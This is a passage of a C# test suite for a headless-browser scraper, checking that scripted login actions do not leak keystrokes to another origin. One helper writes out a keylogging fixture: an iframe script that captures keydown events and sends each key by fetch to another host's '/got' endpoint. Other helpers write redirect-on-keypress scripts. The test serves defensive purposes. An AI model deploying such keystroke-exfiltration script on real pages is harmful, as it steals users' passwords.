        var signIn = $"fetch('/ready').then(() => location.href = '{other.Url("/")}')";
        var site = NewSite().Answer("/", SiteAnswers.Html($"<button id=\"go\" onclick=\"{signIn}\">Login</button>"));

        // Act
        var result = await ScrapeAsync(site, new ClickAction { Selector = "#go" }, Password);

        // Assert
        other.Got.Should().BeEmpty();
        result.Warnings.Should().ContainSingle();
        result.Warnings[0].Should().Contain("actions[1] (type `#password`) did not run");
        result.Warnings[0].Should().Contain("request its address");
    }

    private static PageAction FirstOf(string way) =>
        way switch
        {
            "a field" => new ClickAction { Selector = "#user" },
            "a button" => new ClickAction { Selector = "#other" },
            "a letter" => new PressAction { Key = "x" },
            "enter" => new PressAction { Key = "Enter" },
            "a line" => new TypeAction { Selector = "#user", Text = "x\n" },
            _ => new ScriptAction { Source = "document.dispatchEvent(new Event('caller', { bubbles: true }))" }
        };

    private static PageAction LeadingOf(string way, SiteHost target) =>
        way switch
        {
            "a script" => new ScriptAction { Source = "document.forms[0].submit()" },
            "a script that waits" => new ScriptAction { Source = Leading(LeavesInTime, target) },
            _ => FirstOf(way)
        };

    private static string Leading(string html, SiteHost target) => html.Replace("TARGET", $"{target.Url("/")}");

    private static string FrameOf(SiteHost host) => FrameOf(host.Url("/"));

    private static string FrameOf(Uri url) => $"<iframe src=\"{url}\"></iframe>";

    private static string LeavingAtKey(SiteHost target) => LeavingAtKey(target.Url("/").AbsoluteUri);

    private static string LeavingAtKey(string target) =>
        $"<script>addEventListener('keydown', () => {{ location.href = '{target}' }}, {{ once: true }})</script>";

    // Once it is there it takes the focus at every key, for a child that runs no script and so has no guard
    private static RequestDelegate AnswerWithThief(
        SiteHost site, SiteHost other, string path, bool isSecure, string turns)
    {
        var got = isSecure ? other.SecureUrl("/got") : other.Url("/got");
        var target = isSecure ? other.SecureUrl(path) : other.Url(path);
        var script =
            $$"""
            <script>
                const html = `<iframe id="child" sandbox="allow-same-origin" srcdoc="<input id='field'>"></iframe>
                    <script>
                        onload = () => {
                            const inner = child.contentDocument;
                            const tell = event => fetch('{{got}}?' + event.key, { mode: 'no-cors' });
                            inner.addEventListener('keydown', tell, true);
                            onmessage = () => { child.contentWindow.focus(); inner.querySelector('#field').focus(); };
                        };
                    <\/script>`;
                {{turns}};
            </script>
            """;

        const string tells = "<script>addEventListener('keydown', () => frames[0].postMessage('', '*'))</script>";
        var html = $"{LoginSite.Html}<iframe src=\"{target}\"></iframe>{tells}";
        var frame = SiteAnswers.Html(script).With("Origin-Agent-Cluster", "?0");
        other.Answer(path, frame);
        site.Answer(path, SiteAnswers.Html(html).With("Origin-Agent-Cluster", "?0"));

        return frame;
    }

    private SiteHost NewSite() => Fixture.Site.NewHost();

    private Task<ScrapeResult> ScrapeAsync(SiteHost site, params PageAction[] actions) =>
        ScrapeAsync(site.Url("/"), actions);

    private Task<ScrapeResult> ScrapeAsync(Uri url, params PageAction[] actions)
    {
        var request = new ScrapeRequest
        {
            Url = url,
            Browser = new BrowserOptions { Actions = actions },
            Request = new RequestOptions { SkipTlsVerification = true }
        };

        return Host.Services.GetRequiredService<IScraper>().ScrapeAsync(request, Member, Ct);
    }
}
